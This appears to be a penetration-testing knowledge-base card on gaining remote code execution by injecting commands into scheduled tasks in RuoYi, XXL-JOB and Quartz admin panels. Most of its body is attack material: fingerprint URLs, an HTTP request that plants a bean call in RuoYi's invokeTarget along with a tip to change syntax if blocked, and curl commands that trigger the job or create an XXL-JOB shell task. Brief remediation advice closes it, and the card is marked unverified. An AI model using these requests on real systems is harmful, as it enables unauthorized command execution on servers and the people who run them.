---
title: Admin Scheduled Task / Cron Job Injection (Quartz, XXL-JOB, RuoYi)
cve: None (feature abuse)
severity: critical
cvss: 9.1
product: RuoYi/XXL-JOB/Quartz admin panel
versions: Any
ports: 80, 443, 8080
keywords: scheduled task, quartz, xxl-job, ruoyi, rce, cron job
entry: Task execution content / cron expression writable
verified: false
sources: Compiled from public sources (feature abuse category)
---

## Fingerprint

```
GET  /monitor/job          → RuoYi scheduled task page
GET  /xxl-job-admin        → XXL-JOB console
POST /monitor/job/add      {"invokeTarget":"...","cronExpression":"0/5 * * * * ?"}
```

## Preconditions

- Able to reach the admin panel (weak credentials / privilege escalation / unauthenticated all work);
- A "create/edit scheduled task" menu is available.

## PoC

```http
### RuoYi: inject a bean call into invokeTarget (if commonly blocked, switch to another syntax)
POST /monitor/job/add HTTP/1.1
Authorization: Bearer <token>

{"jobName":"x","jobGroup":"DEFAULT","invokeTarget":"ryTask.ryParams('id')","cronExpression":"0/5 * * * * ?","misfirePolicy":"1","concurrent":"1","status":"0"}
```

```bash
# Run once immediately, watch for output or out-of-band callback
curl -s -X PUT https://target/monitor/job/run -H "Authorization: Bearer <t>" -d 'jobId=1&jobGroup=DEFAULT'
# Verdict: command output appears in the task log / attacker receives a callback
```

```bash
# XXL-JOB: create a GLUE(Shell) task
curl -s -X POST 'https://target/xxl-job-admin/jobinfo/add' -b /tmp/xxl.jar \
  -d 'jobGroup=1&jobDesc=x&executorHandler=&glueType=GLUE_SHELL&glueSource=id&cronGen_display=0/5 * * * * ?&executorRouteStrategy=FIRST'
```

## Exploitation Steps

1. First confirm the menu is reachable (privilege escalation also counts as an entry point);
2. Create a task at the lowest frequency (60 seconds), executing `id` or a callback;
3. A hit means RCE — log it immediately, don't leave persistent tasks behind;
4. Evidence: task creation response + execution log.

## Remediation and Mitigation

- Strong admin credentials + 2FA; allow only whitelisted beans for scheduled tasks (newer RuoYi versions disable this by default);
- Keep the XXL-JOB admin side internal-only, and disable GLUE mode by default.

## References

- RuoYi official security notes; XXL-JOB security configuration docs.
